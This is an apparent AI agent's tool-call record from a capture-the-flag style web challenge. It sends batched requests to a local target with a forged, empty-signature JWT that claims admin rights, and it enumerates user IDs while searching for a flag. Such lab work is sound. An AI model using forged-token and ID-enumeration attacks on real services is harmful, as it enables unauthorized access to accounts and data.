# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 遍历10033-10040空签名JWT寻找差异化响应

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 若某user_id返回非1847B或含flag则命中，否则转向端点枚举","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32791","concurrent":10,"delay-seconds":0,"headers":"Cookie: auth_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6InRlc3QiLCJ1c2VyX2lkIjoxMDAzMywidXNlcl90eXBlIjoiYWRtaW4ifQ.; session=eyJ1c2VyX2lkIjoxMDAzMn0.ahf2yA.EZlmhpFJjws8Ub9CZlaF9sbmxIs","https":"auto","keyword":"flag","max-body-size":4096,"method":"GET","redirect-times":0,"timeout":10},"human_readable_thought":"遍历10033-10040空签名JWT寻找差异化响应","identifier":"enum_user_ids_empty_sig_jwt","next_movements":[{"id":"enum_valid_user_ids_empty_sig","op":"doing"}]}
```

